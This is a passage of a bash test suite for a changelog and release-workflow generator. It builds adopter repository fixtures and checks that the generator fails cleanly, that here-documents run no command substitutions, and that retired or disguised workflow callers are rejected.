        backslashes = len(line[:match.start()]) - len(line[:match.start()].rstrip("\\"))
        if backslashes % 2 == 0:
            yield match.start()


pending = []
for number, line in enumerate(open(sys.argv[1], encoding="utf-8").read().split("\n"), 1):
    if pending:
        strip_tabs, quoted, delimiter = pending[0]
        if (line.lstrip("\t") if strip_tabs else line) == delimiter:
            pending.pop(0)
            continue
        if not quoted and any(True for _ in live_substitutions(line)):
            print(f"{number}: {line.strip()[:100]}")
        continue
    for match in OPENER.finditer(line):
        pending.append((match.group(1) == "-", match.group(2) != "", match.group(3)))
PY
heredoc_guard_case() {
  # heredoc_guard_case <label> <expected findings> <file body>
  local fixture="$tmproot/heredoc-guard-$1.sh" found
  printf '%s\n' "$3" >"$fixture"
  found="$(python3 "$heredoc_guard" "$fixture" | grep -c .)"
  [ "$found" = "$2" ] \
    && pass "the here-document guard reports $2 substitution(s) for $1" \
    || fail "the here-document guard reported $found substitution(s) for $1, expected $2"
}
# shellcheck disable=SC2016 # each body is a fixture for the guard, never run
{
  heredoc_guard_case "an escaped substitution" 0 $'cat <<EOF\n\\$(not run)\nEOF'
  heredoc_guard_case "a substitution behind an escaped backslash" 1 $'cat <<EOF\n\\\\$(run)\nEOF'
  heredoc_guard_case "a here-string followed by a substitution" 1 $'grep -q x <<<ready\nz="$(run)"\ncat <<EOF\n$(run)\nEOF'
  heredoc_guard_case "a tab-stripped terminator" 1 $'cat <<-EOF\n\tplain\n\tEOF\ncat <<\'Q\'\n$(quoted)\nQ\ncat <<EOF\n$(run)\nEOF'
  heredoc_guard_case "two here-documents opened on one line" 2 $'cat <<\'A\' <<B\n$(quoted)\nA\n$(run)\nB\ncat <<EOF\n$(run)\nEOF'
}
heredoc_substitutions="$(python3 "$heredoc_guard" "$gen")"
[ -z "$heredoc_substitutions" ] \
  && pass "no unquoted here-document in the generator runs a command substitution" \
  || fail "the generator runs command substitutions inside unquoted here-documents: $(tr '\n' ';' <<<"$heredoc_substitutions")"
injected_generator_git_dir="$(git -C "$repo_root" rev-parse --absolute-git-dir)"
inject_generator() {
  # inject_generator <name> <function> <line>: a generator copy with <line> as
  # the first command of <function>, run against this repository's objects.
  local copy="$tmproot/injected-generators/$1/scripts/gen-changelog-caller.sh"
  mkdir -p "$(dirname "$copy")"
  python3 - "$gen" "$copy" "$2" "$3" <<'PY'
import sys

source, target, function, line = sys.argv[1:]
text = open(source, encoding="utf-8").read()
header = function + "() {\n"
if text.count(header) != 1:
    raise SystemExit("cannot inject into " + function)
open(target, "w", encoding="utf-8").write(text.replace(header, header + line + "\n"))
PY
  printf '%s\n' "$copy"
}
# A copy that cannot run, or cannot resolve the contract digest, also exits
# nonzero with no output. The injected function's own stderr sentinel is what
# shows it ran and stopped the mode; the exit status itself is not contractual.
injected_err="$tmproot/injected-generator.err"
while IFS='|' read -r injected_function injected_mode injected_args; do
  injected_gen="$(inject_generator "fail-$injected_function-$injected_mode" "$injected_function" \
    "  echo \"injected-failure:$injected_function\" >&2; return 3")"
  injected_status=0
  # shellcheck disable=SC2086 # the extra generator arguments are word-split on purpose
  injected_out="$(GIT_DIR="$injected_generator_git_dir" bash "$injected_gen" "$injected_mode" "$sha" $injected_args 2>"$injected_err")" \
    || injected_status=$?
  if [ "$injected_status" -eq 0 ]; then
    fail "the generator exited 0 when $injected_function failed inside $injected_mode"
  elif ! grep -qxF -- "injected-failure:$injected_function" "$injected_err"; then
    fail "$injected_mode exited $injected_status without the injected sentinel, so $injected_function never ran: $(head -c 300 "$injected_err" | tr '\n' ' ')"
  elif [ -n "$injected_out" ]; then
    fail "a failing $injected_function stopped $injected_mode only after emitting output"
  else
    pass "a failing $injected_function stops $injected_mode with no output"
  fi
done <<'INJECTIONS'
release_snapshot_with|release-node|
release_snapshot_job|release-snapshot|
release_artifact_build_job_for|release-artifact|--build-runner ubuntu-24.04
release_snapshot_job|contract-test|
emit_verify_dependency_steps|release-node|
INJECTIONS
injected_warning_gen="$(inject_generator warning release_snapshot_with '  echo "injected rendering warning" >&2')"
injected_warning_failures="$(
  # A fresh count in a subshell: this case asserts that capture_mode FAILS.
  # shellcheck disable=SC2034 # read by capture_mode
  capture_gen="$injected_warning_gen" GIT_DIR="$injected_generator_git_dir"
  export GIT_DIR
  mode_capture_failures=0
  capture_mode injected_warning_release release-node "$sha" >/dev/null
  printf '%s' "$mode_capture_failures"
)"
[ "$injected_warning_failures" = 1 ] \
  && pass "capture_mode refuses a generator mode that succeeded while writing to stderr" \
  || fail "capture_mode accepted a generator mode that wrote to stderr (failures: ${injected_warning_failures:-none})"
if generator_only_row; then
  [ "$fails" -eq 0 ] || exit 1
  echo "All generator contract assertions passed."
  exit 0
fi
fi
# END generator-only assertions
# Content-addressed by ref, so seeding that cache path with THIS repository's
# changelog.py makes the run hermetic and exercises the contract as it stands in
# this pull request. $sha cannot exist upstream, so a seeding bug fails loudly
# with a 404 rather than quietly passing against whatever is published.
export XDG_CACHE_HOME="$tmproot/adopter-cache"
mkdir -p "$XDG_CACHE_HOME/verjson-changelog/$sha"
cp "$contract_src" "$XDG_CACHE_HOME/verjson-changelog/$sha/changelog.py"

build_adopter() {
  # build_adopter <dir> [with-release-workflow: yes|no|legacy] [caller]
  #
  # `yes` installs the GENERATED release caller, which is what an adopter is now
  # told to commit. `legacy` reproduces the hand-copied verjson-payments shape
  # every migrated repository carried before #463/#464/#465: it verifies nothing
  # before the irreversible snapshot, installs with GITHUB_TOKEN, and lets the
  # two halves of one release route onto two runner pools.
  local dir="$1" with_release="${2:-yes}" caller="${3:-workflow}" release_mode="${4:-release-node}"
  # Default adopters are identical. Later cases copy the pristine snapshot instead of
  # regenerating the caller set and committing it again (#1733). The snapshot is
  # built on the first selected use, so a shard skips it when no selected case
  # needs a default adopter (#1978).
  if [ "$with_release" = yes ] && [ "$caller" = workflow ] && [ "$release_mode" = release-node ] \
    && [ "${caller_building_pristine:-}" != 1 ]; then
    ensure_pristine_adopter
    rm -rf "$dir"
    cp -a "$adopter_template" "$dir"
    note_fixture_materialization
    return 0
  fi
  note_fixture_materialization
  mkdir -p "$dir/NEXT" "$dir/scripts" "$dir/.github/workflows"
  write_generated_fixture "$dir/.github/CODEOWNERS" codeowners "$sha"
  write_generated_fixture "$dir/scripts/render-next.sh" renderer "$sha"
  write_generated_fixture "$dir/.github/workflows/changelog.yml" "$caller" "$sha"
  write_generated_fixture "$dir/.github/workflows/changelog-contract.yml" pr-gate "$sha"
  if [ "$caller" = generated-artifacts-with-adr-index ]; then
    write_generated_fixture "$dir/scripts/gen-adr-index.sh" adr-index-generator "$sha"
    chmod +x "$dir/scripts/gen-adr-index.sh"
    # The generator and the suite that covers it are one set (#1380).
    write_generated_fixture "$dir/scripts/gen-adr-index.test.sh" adr-index-test "$sha"
  fi
  cp "$emitted" "$dir/scripts/changelog-contract.test.sh"
  chmod +x "$dir/scripts/render-next.sh" "$dir/scripts/changelog-contract.test.sh"
  if [ "$with_release" = yes ]; then
    if [ "$release_mode" = release-artifact ]; then
      write_generated_fixture "$dir/.github/workflows/release.yml" \
        "$release_mode" "$sha" --build-runner ubuntu-24.04
    else
      write_generated_fixture "$dir/.github/workflows/release.yml" \
        "$release_mode" "$sha"
    fi
    write_generated_fixture "$dir/.github/workflows/release-propose.yml" \
      release-propose "$sha" --autonomy propose
  elif [ "$with_release" = legacy ]; then
    cat >"$dir/.github/workflows/release.yml" <<YAML
name: release
on:
  workflow_dispatch:
    inputs:
      version:
        required: true
        type: string
jobs:
  snapshot:
    uses: verJSON/.github/.github/workflows/changelog-release.yml@$sha
    with:
      contract_ref: $sha
      version: \${{ inputs.version }}
    secrets:
      push_token: \${{ secrets.ORG_ADMIN_TOKEN }}
  publish:
    needs: snapshot
    runs-on: ubuntu-24.04
    steps:
      - run: npm ci
        env:
          NODE_AUTH_TOKEN: \${{ secrets.GITHUB_TOKEN }}
      - run: npm test
YAML
  fi
  # Quoted, because that is what adopters actually write: YAML requires a quoted
  # scalar wherever a value contains `: `, which is every conventional-commit
  # title. An unquoted fixture let the emitted suite ship a front-matter parser
  # that kept the quotes as literal text and then reported the correctly-written
  # title as missing, so the fixture carries the real spelling.
  cat >"$dir/NEXT/2026-08-01-issue-7-first.md" <<'FRAGMENT'
---
date: 2026-08-01
issue: 7
title: 'fix(caller): first entry'
---

Body.
FRAGMENT
  cat >"$dir/NEXT/2026-07-31-issue-20260731T120000Z-second.md" <<'FRAGMENT'
---
date: 2026-07-31
id: 20260731T120000Z
title: Second entry
---

Body.
FRAGMENT
  git -C "$dir" init -q
  git -C "$dir" config user.name Test
  git -C "$dir" config user.email test@example.com
  git -C "$dir" add -A
  git -C "$dir" commit -qm initial
}

# Shared adopter trees. Each is built on the first selected use in this shard
# and then copied, so unselected cases do not pay for generation (#1978).
ensure_pristine_adopter() {
  adopter="${adopter:-$tmproot/adopter}"
  adopter_template="${adopter_template:-$tmproot/adopter-template}"
  if [ -d "$adopter_template/.git" ]; then
    return 0
  fi
  caller_building_pristine=1
  build_adopter "$adopter"
  caller_building_pristine=
  cp -a "$adopter" "$adopter_template"
  note_fixture_materialization
}

ensure_released_adopter() {
  ensure_pristine_adopter
  if [ -f "$adopter.fixture-released" ]; then
    return 0
  fi
  python3 "$contract_src" release --repo-root "$adopter" --version v1.0.0 >/dev/null 2>&1
  : >"$adopter.fixture-released"
  note_fixture_materialization
}

copy_adopter_fixture() {
  # copy_adopter_fixture <dest> <pristine|released>
  local dest="$1" epoch="${2:-pristine}"
  if [ "$epoch" = released ]; then
    ensure_released_adopter
  else
    ensure_pristine_adopter
  fi
  rm -rf "$dest"
  cp -a "$adopter" "$dest"
  note_fixture_materialization
}

require_shared_fixture() {
  local source="$1"
  case "$source" in
    "$tmproot/adopter"|"$tmproot/adopter-template") ensure_pristine_adopter ;;
    "$tmproot/adopter-artifact") ensure_artifact_adopter ;;
    "$tmproot/adopter-artifact-private") ensure_private_artifact_adopter ;;
    "$tmproot/adopter-artifact-private-upper-scope") ensure_upper_scope_adopter ;;
    "$tmproot/adopter-generated-artifacts") ensure_generated_adopter ;;
    "$tmproot/adopter-generated-artifacts-adr") ensure_adr_adopter ;;
    "$tmproot/adopter-refs") ensure_refs_adopter ;;
    "$tmproot/adopter-foreign-codeowners") ensure_foreign_adopter ;;
    "$tmproot/adopter-nested-only-release") ensure_nested_adopter ;;
    "$tmproot/adopter-multi-release") ensure_multi_release_adopter ;;
    "$tmproot/adopter-custom-release") ensure_custom_adopter ;;
  esac
}

ensure_artifact_adopter() {
  artifact_adopter="${artifact_adopter:-$tmproot/adopter-artifact}"
  if [ -f "${artifact_adopter}.fixture-base" ]; then
    return 0
  fi
  build_artifact_adopter "$artifact_adopter"
  : >"${artifact_adopter}.fixture-base"
}

ensure_private_artifact_adopter() {
  private_artifact_adopter="${private_artifact_adopter:-$tmproot/adopter-artifact-private}"
  if [ -f "${private_artifact_adopter}.fixture-base" ]; then
    return 0
  fi
  ensure_artifact_adopter
  cp -a "$artifact_adopter" "$private_artifact_adopter"
  write_generated_fixture "$private_artifact_adopter/.github/workflows/release.yml" \
    release-artifact "$sha" \
    --build-runner '${{ fromJSON(vars.CI_LANE_TRUSTED_MACOS) }}' \
    --build-runner '${{ fromJSON(vars.CI_LANE_TRUSTED_WINDOWS) }}' \
    --approved-internal-package @verjson/ai
  write_generated_fixture "$private_artifact_adopter/scripts/changelog-contract.test.sh" \
    contract-test "$sha" \
    --build-runner '${{ fromJSON(vars.CI_LANE_TRUSTED_MACOS) }}' \
    --build-runner '${{ fromJSON(vars.CI_LANE_TRUSTED_WINDOWS) }}' \
    --approved-internal-package @verjson/ai
  chmod +x "$private_artifact_adopter/scripts/changelog-contract.test.sh"
  cat >"$private_artifact_adopter/package-lock.json" <<'LOCK'
{"name":"private-release","lockfileVersion":3,"packages":{"":{"name":"private-release"},"node_modules/@verjson/ai":{"name":"@verjson/ai","version":"1.0.0","resolved":"https://npm.pkg.github.com/download/@verjson/ai/1.0.0/hash","integrity":"sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=="}}}
LOCK
  git -C "$private_artifact_adopter" add .github/workflows/release.yml scripts/changelog-contract.test.sh package-lock.json
  git -C "$private_artifact_adopter" commit -qm 'enable private release dependency acquisition'
  : >"${private_artifact_adopter}.fixture-base"
}

ensure_upper_scope_adopter() {
  upper_scope_adopter="${upper_scope_adopter:-$tmproot/adopter-artifact-private-upper-scope}"
  if [ -f "${upper_scope_adopter}.fixture-base" ]; then
    return 0
  fi
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$upper_scope_adopter"
  sed -i 's|download/@verjson/ai/|download/@verJSON/ai/|g' "$upper_scope_adopter/package-lock.json"
  : >"${upper_scope_adopter}.fixture-base"
}

ensure_generated_adopter() {
  generated_adopter="${generated_adopter:-$tmproot/adopter-generated-artifacts}"
  if [ -f "${generated_adopter}.fixture-base" ]; then
    return 0
  fi
  build_adopter "$generated_adopter" no generated-artifacts
  : >"${generated_adopter}.fixture-base"
}

ensure_adr_adopter() {
  adr_adopter="${adr_adopter:-$tmproot/adopter-generated-artifacts-adr}"
  if [ -f "${adr_adopter}.fixture-base" ]; then
    return 0
  fi
  build_adopter "$adr_adopter" no generated-artifacts-with-adr-index
  : >"${adr_adopter}.fixture-base"
}

ensure_refs_adopter() {
  refs_adopter="${refs_adopter:-$tmproot/adopter-refs}"
  if [ -f "${refs_adopter}.fixture-base" ]; then
    return 0
  fi
  build_adopter "$refs_adopter"
  cat >"$refs_adopter/NEXT/2026-08-03-issue-5-refs.md" <<'FRAGMENT'
---
date: 2026-08-03
issue: 5
refs: 16
title: 'fix(caller): an entry that links a second issue'
---

Body.
FRAGMENT
  commit_fixture "$refs_adopter" refs
  : >"${refs_adopter}.fixture-base"
}

ensure_foreign_adopter() {
  foreign_adopter="${foreign_adopter:-$tmproot/adopter-foreign-codeowners}"
  if [ -f "${foreign_adopter}.fixture-base" ]; then
    return 0
  fi
  copy_adopter_fixture "$foreign_adopter" pristine
  write_generated_fixture "$foreign_adopter/.github/CODEOWNERS" \
    codeowners "$sha" --codeowners-org Acme --codeowners-team platform
  write_generated_fixture "$foreign_adopter/scripts/changelog-contract.test.sh" \
    contract-test "$sha" --codeowners-org Acme --codeowners-team platform
  : >"${foreign_adopter}.fixture-base"
}

ensure_nested_adopter() {
  nested_adopter="${nested_adopter:-$tmproot/adopter-nested-only-release}"
  if [ -f "${nested_adopter}.fixture-base" ]; then
    return 0
  fi
  build_adopter "$nested_adopter"
  write_generated_fixture "$nested_adopter/.github/workflows/release.yml" \
    release-node "$sha" --only-package-dir packages/cli-schema \
    --default-prefix schema-v --default-component cli-schema
  write_generated_fixture "$nested_adopter/scripts/changelog-contract.test.sh" \
    contract-test "$sha" --only-package-dir packages/cli-schema
  : >"${nested_adopter}.fixture-base"
}

ensure_multi_release_adopter() {
  multi_release_adopter="${multi_release_adopter:-$tmproot/adopter-multi-release}"
  if [ -f "${multi_release_adopter}.fixture-base" ]; then
    return 0
  fi
  build_adopter "$multi_release_adopter"
  write_generated_fixture "$multi_release_adopter/.github/workflows/release.yml" \
    release-node "$sha"
  write_generated_fixture "$multi_release_adopter/.github/workflows/release-cli-schema.yml" \
    release-node "$sha" --only-package-dir packages/cli-schema
  write_generated_fixture "$multi_release_adopter/scripts/changelog-contract.test.sh" \
    contract-test "$sha" \
    --release-caller-package-dirs .github/workflows/release-cli-schema.yml=packages/cli-schema
  chmod +x "$multi_release_adopter/scripts/changelog-contract.test.sh"
  : >"${multi_release_adopter}.fixture-base"
}

ensure_custom_adopter() {
  custom_adopter="${custom_adopter:-$tmproot/adopter-custom-release}"
  if [ -f "${custom_adopter}.fixture-base" ]; then
    return 0
  fi
  build_adopter "$custom_adopter"
  printf '%s\n' "$custom_release" >"$custom_adopter/.github/workflows/release.yml"
  printf '%s\n' "$custom_contract" >"$custom_adopter/scripts/changelog-contract.test.sh"
  chmod +x "$custom_adopter/scripts/changelog-contract.test.sh"
  : >"${custom_adopter}.fixture-base"
}

build_split_adopter() {
  local dir="$1"
  build_adopter "$dir" no workflow
  write_generated_fixture "$dir/.github/workflows/generated-artifacts.yml" \
    generated-artifacts-with-adr-index "$sha"
  write_generated_fixture "$dir/scripts/gen-adr-index.sh" adr-index-generator "$sha"
  chmod +x "$dir/scripts/gen-adr-index.sh"
  git -C "$dir" add -A
  git -C "$dir" commit -qm 'add generated artifacts caller'
}

run_adopter() {
  local status=0 adopter_log cache_env=() case_id
  case_id="$(basename "$1")"
  if [ "${caller_case_nested:-}" != 1 ]; then
    if ! caller_case_take "$case_id" announce; then
      return 0
    fi
  fi
  # A synchronous suite keeps running beside scheduled snapshots. It does not
  # wait for them: isolation already keeps their logs off this run.out (#1733).
  adopter_log="$1.contract-out"
  if [ "${ADOPTER_ISOLATED_LOG:-}" = 1 ]; then
    mkdir -p "$1.cache/verjson-changelog/$sha"
    cp -a "$XDG_CACHE_HOME/verjson-changelog/$sha/." "$1.cache/verjson-changelog/$sha/"
    cache_env=("XDG_CACHE_HOME=$1.cache")
  fi
  (
    cd "$1" && env "${cache_env[@]}" "GITHUB_REPOSITORY_OWNER=${ADOPTER_GITHUB_OWNER:-}" ./scripts/changelog-contract.test.sh
  ) >"$adopter_log" 2>&1 || status=$?
  if [ "${ADOPTER_ISOLATED_LOG:-}" != 1 ]; then
    last_rejection_pid=
    cp "$adopter_log" "$tmproot/run.out"
  fi
  return "$status"
}

# Independent adopter mutations share no directory. Run several at once on this
# job's CPUs instead of occupying the runner for one suite at a time (#1733).
# Under actions-ci the group runner states the CPUs this job may use (its CFS
# quota, not just nproc); a standalone run falls back to nproc.
ADOPTER_SLOTS="${ADOPTER_SLOTS:-${ACTIONS_CI_AVAILABLE_CPUS:-$(nproc 2>/dev/null || echo 2)}}"
[ "$ADOPTER_SLOTS" -gt 16 ] && ADOPTER_SLOTS=16
[ "$ADOPTER_SLOTS" -ge 1 ] || ADOPTER_SLOTS=1
adopter_job_pids=()
adopter_job_results=()
reject_seq=0

record_adopter_job() {
  local result="$1" status="$2" count=0
  if [ -f "$result" ]; then
    count="$(tr -cd '0-9' <"$result")"
    [ -n "$count" ] || count=1
    fails=$((fails + count))
  else
    fails=$((fails + 1))
    printf 'FAIL - adopter job exited %s without a result\n' "$status"
  fi
}

reap_adopter_pid() {
  local target="$1" i pid result status
  local -a kept_pids=() kept_results=()
  for i in "${!adopter_job_pids[@]}"; do
    pid="${adopter_job_pids[$i]}"
    result="${adopter_job_results[$i]}"
    if [ "$pid" != "$target" ]; then
      kept_pids+=("$pid")
      kept_results+=("$result")
      continue
    fi
    status=0
    wait "$pid" || status=$?
    record_adopter_job "$result" "$status"
  done
  if [ "${#kept_pids[@]}" -eq 0 ]; then
    adopter_job_pids=()
    adopter_job_results=()
  else
    adopter_job_pids=("${kept_pids[@]}")
    adopter_job_results=("${kept_results[@]}")
  fi
}

sync_last_rejection() {
  if [ -n "${last_rejection_pid:-}" ]; then
    reap_adopter_pid "$last_rejection_pid"
    if [ -n "${last_rejection_log:-}" ] && [ -f "$last_rejection_log" ]; then
      cp "$last_rejection_log" "$tmproot/run.out"
      # Suites print the tree they ran in. Scheduled jobs run on a snapshot so
      # the caller can keep mutating the original; rewrite that snapshot path
      # back before assertions that name the caller's directory.
      if [ -n "${last_rejection_copy:-}" ] && [ -n "${last_rejection_origin:-}" ]; then
        sed -i "s|$last_rejection_copy|$last_rejection_origin|g" "$tmproot/run.out"
      fi
    fi
    last_rejection_pid=
    last_rejection_copy=
    last_rejection_origin=
  fi
}

pump_adopter_jobs() {
  local pid result status
  while [ "${#adopter_job_pids[@]}" -ge "$ADOPTER_SLOTS" ]; do
    pid="${adopter_job_pids[0]}"
    result="${adopter_job_results[0]}"
    status=0
    wait "$pid" || status=$?
    record_adopter_job "$result" "$status"
    if [ "${#adopter_job_pids[@]}" -gt 1 ]; then
      adopter_job_pids=("${adopter_job_pids[@]:1}")
      adopter_job_results=("${adopter_job_results[@]:1}")
    else
      adopter_job_pids=()
      adopter_job_results=()
    fi
  done
}

drain_adopter_jobs() {
  local pid result status
  while [ "${#adopter_job_pids[@]}" -gt 0 ]; do
    pid="${adopter_job_pids[0]}"
    result="${adopter_job_results[0]}"
    status=0
    wait "$pid" || status=$?
    record_adopter_job "$result" "$status"
    if [ "${#adopter_job_pids[@]}" -gt 1 ]; then
      adopter_job_pids=("${adopter_job_pids[@]:1}")
      adopter_job_results=("${adopter_job_results[@]:1}")
    else
      adopter_job_pids=()
      adopter_job_results=()
    fi
  done
}


schedule_adopter_script() {
  local dir="$1" script="$2" seq result copy case_id
  case_id="$(basename "$dir")"
  if ! caller_case_take "$case_id" announce; then
    return 0
  fi
  reject_seq=$((reject_seq + 1))
  seq="$reject_seq"
  result="$tmproot/sched-result-$seq"
  copy="$tmproot/sched-$seq"
  rm -rf "$copy"
  cp -a "$dir" "$copy"
  (
    fails=0
    status=0
    caller_case_nested=1
    ADOPTER_ISOLATED_LOG=1
    run_adopter "$copy" || status=$?
    # shellcheck disable=SC2034 # read by the assertion script evaluated below
    ADOPTER_LOG="$copy.contract-out"
    eval "$script" || true
    printf '%s\n' "$fails" >"$result"
  ) &
  last_rejection_pid="$!"
  last_rejection_log="$copy.contract-out"
  last_rejection_copy="$copy"
  last_rejection_origin="$dir"
  adopter_job_pids+=("$last_rejection_pid")
  adopter_job_results+=("$result")
  pump_adopter_jobs
}

# For a scheduled script: the emitted suite stops at its first failure with
# exit 1 and a FAIL line naming it. Any other failure is nonzero too, so the
# reason is what shows the invariant under test refused the adopter (#1994).
# Only the failure report counts, from the first FAIL line to the end: the
# `ok -` lines before it can carry a reason's text, and two reasons sit on the
# indented lines that continue a FAIL. One awk reads the whole log, so no pipe
# feeds an early-exiting consumer (#1430/#1445).
# Reads the job's own $status and $ADOPTER_LOG.
failure_report_names() { # failure_report_names <reason> <log>
  REASON="$1" awk '
    /^FAIL - / { reporting = 1 }
    reporting && index($0, ENVIRON["REASON"]) { found = 1 }
    END { exit !found }
  ' "$2"
}
expect_scheduled_rejection() {
  # expect_scheduled_rejection <reason> <pass-msg> <accepted-msg>
  if [ "$status" -eq 0 ]; then
    fail "$3"
  elif [ "$status" -eq 1 ] && failure_report_names "$1" "$ADOPTER_LOG"; then
    pass "$2"
  else
    fail "rejected for a reason other than '$1' (exit $status), so unproven: $2: $(tail -2 "$ADOPTER_LOG")"
  fi
}

adopter="$tmproot/adopter"
adopter_template="$tmproot/adopter-template"
if caller_case_prepare "$(basename "$adopter")" owner_1; then
  build_adopter "$adopter"
  copy_adopter_fixture "$adopter_template" pristine
  export ADOPTER_GITHUB_OWNER=Acme
fi
schedule_adopter_script "$adopter" '
  if [ "$status" -ne 0 ] && grep -qF "CODEOWNERS organization does not match" "$ADOPTER_LOG"; then
    pass "default ownership rejects a foreign GitHub repository owner"
  else fail "default ownership accepted a foreign GitHub repository owner"; fi
'
unset ADOPTER_GITHUB_OWNER
foreign_adopter="$tmproot/adopter-foreign-codeowners"
if caller_case_prepare "$(basename "$foreign_adopter")" owner_2; then
  ensure_foreign_adopter
fi
schedule_adopter_script "$foreign_adopter" '
  if [ "$status" -eq 0 ]; then pass "foreign generated ownership passes"; else fail "foreign generated ownership failed"; fi
'
if caller_case_prepare "$(basename "$foreign_adopter")" owner_3; then
  ensure_foreign_adopter
  printf "* @Acme/other\n" >>"$foreign_adopter/.github/CODEOWNERS"
fi
schedule_adopter_script "$foreign_adopter" '
  if [ "$status" -ne 0 ] && grep -qF ".github/CODEOWNERS is not the generated artifact" "$ADOPTER_LOG"; then
    pass "foreign generated ownership rejects tampering"
  else fail "foreign generated ownership did not reject tampering"; fi
'

fixture_owned_here owner_1 <<'FIXTURE_OWNER'
[ -f "$adopter/.github/workflows/release.yml" ] \
  && [ ! -e "$adopter/.github/workflows/changelog-release.yml" ] \
  && pass "generated adopter installs the canonical release caller path" \
  || fail "generated adopter does not use only .github/workflows/release.yml"
FIXTURE_OWNER
fixture_owned_here owner_1 <<'FIXTURE_OWNER'
grep -q "changelog-release.yml@$sha" "$adopter/.github/workflows/release.yml" \
  && grep -qE "^ +contract_ref: $sha$" "$adopter/.github/workflows/release.yml" \
  && pass "canonical release caller pins uses and contract_ref to the same commit" \
  || fail "canonical release caller does not bind uses and contract_ref to $sha"
FIXTURE_OWNER
fixture_owned_here owner_1 <<'FIXTURE_OWNER'
grep -q "release-propose.yml@$sha" "$adopter/.github/workflows/release-propose.yml" \
  && grep -qE "^ +contract_ref: $sha$" "$adopter/.github/workflows/release-propose.yml" \
  && pass "canonical release proposer pins uses and contract_ref to the same commit" \
  || fail "canonical release proposer does not bind uses and contract_ref to $sha"
FIXTURE_OWNER

stale_renovate_caller="$tmproot/adopter-stale-renovate-caller"
if caller_case_prepare "$(basename "$stale_renovate_caller")" owner_4; then
  copy_adopter_fixture "$stale_renovate_caller" pristine
  cat >"$stale_renovate_caller/.github/workflows/renovate-changelog.yml" <<EOF
name: Renovate changelog
on:
  pull_request_target:
    types: [opened, reopened, synchronize]
jobs:
  renovate-changelog:
    uses: Verjson/.github/.github/workflows/renovate-changelog.yml@$sha
EOF
fi
schedule_adopter_script "$stale_renovate_caller" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a stale Renovate writer caller"
elif grep -qF 'retired workflow path is present' "$ADOPTER_LOG"; then
  pass "emitted suite rejects the stale Renovate writer caller"
else
  fail "stale Renovate writer caller was rejected for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

renamed_renovate_caller="$tmproot/adopter-renamed-renovate-caller"
if caller_case_prepare "$(basename "$renamed_renovate_caller")" owner_5; then
  copy_adopter_fixture "$renamed_renovate_caller" pristine
  cat >"$renamed_renovate_caller/.github/workflows/dependency-helper.yaml" <<EOF
name: Dependency helper
on:
  pull_request_target:
    types: [opened, reopened, synchronize]
jobs:
  synchronize:
    uses: verJSON/.github/.github/workflows/renovate-changelog.yml@$sha
EOF
fi
schedule_adopter_script "$renamed_renovate_caller" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a renamed caller for the retired Renovate writer"
elif grep -qF 'retired workflow path is present' "$ADOPTER_LOG"; then
  pass "emitted suite rejects the retired writer when caller file and job are renamed"
else
  fail "renamed Renovate writer caller was rejected for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

escaped_renovate_caller="$tmproot/adopter-escaped-renovate-caller"
if caller_case_prepare "$(basename "$escaped_renovate_caller")" owner_6; then
  copy_adopter_fixture "$escaped_renovate_caller" pristine
  cat >"$escaped_renovate_caller/.github/workflows/dependency-hook.yaml" <<EOF
name: Dependency hook
on:
  pull_request_target:
    types: [opened, reopened, synchronize]
jobs:
  synchronize:
    uses: "Verjson/.github/.github/workflows/\u0072enovate-changelog.yml@$sha"
EOF
  grep -qF '\u0072enovate-changelog.yml' \
    "$escaped_renovate_caller/.github/workflows/dependency-hook.yaml" \
    || fail "escaped Renovate caller fixture did not retain the YAML escape"
fi
schedule_adopter_script "$escaped_renovate_caller" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a Unicode-escaped retired Renovate caller"
elif grep -qF 'retired workflow path is present' "$ADOPTER_LOG"; then
  pass "emitted suite rejects a Unicode-escaped retired Renovate caller"
else
  fail "Unicode-escaped Renovate caller was rejected for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

quoted_key_renovate_caller="$tmproot/adopter-quoted-key-renovate-caller"
if caller_case_prepare "$(basename "$quoted_key_renovate_caller")" owner_7; then
  copy_adopter_fixture "$quoted_key_renovate_caller" pristine
  cat >"$quoted_key_renovate_caller/.github/workflows/quoted-helper.yaml" <<EOF
name: Quoted helper
on:
  pull_request_target:
    types: [opened, reopened, synchronize]
jobs:
  synchronize:
    "uses": Verjson/.github/.github/workflows/renovate-changelog.yml@$sha
EOF
fi
schedule_adopter_script "$quoted_key_renovate_caller" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a retired caller with a quoted uses key"
elif grep -qF 'retired workflow path is present' "$ADOPTER_LOG"; then
  pass "emitted suite rejects a retired caller with a quoted uses key"
else
  fail "quoted-key Renovate caller was rejected for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

make_renovate_fixture() {
  local name="$1"
  local fixture="$tmproot/adopter-$name"
  # A command substitution cannot select: the increment would stay in the
  # subshell and the parent would select the same case again (#1978).
  if changelog_caller_case_would_run 0; then
    copy_adopter_fixture "$fixture" pristine
    cat >"$fixture/.github/workflows/$name.yaml"
  else
    cat >/dev/null
  fi
  printf '%s\n' "$fixture"
}

assert_retired_rejected() {
  local fixture="$1"
  schedule_adopter_script "$fixture" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a source mention of the retired Renovate workflow"
elif grep -qF 'retired workflow path is present' "$ADOPTER_LOG"; then
  pass "emitted suite rejects a source mention of the retired Renovate workflow"
else
  fail "retired workflow source mention was rejected for another reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
}

assert_scanner_error() {
  local fixture="$1"
  schedule_adopter_script "$fixture" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted an unsafe workflow file"
elif grep -qF 'cannot safely inspect workflows' "$ADOPTER_LOG"; then
  pass "emitted suite fails closed on an unsafe workflow file"
else
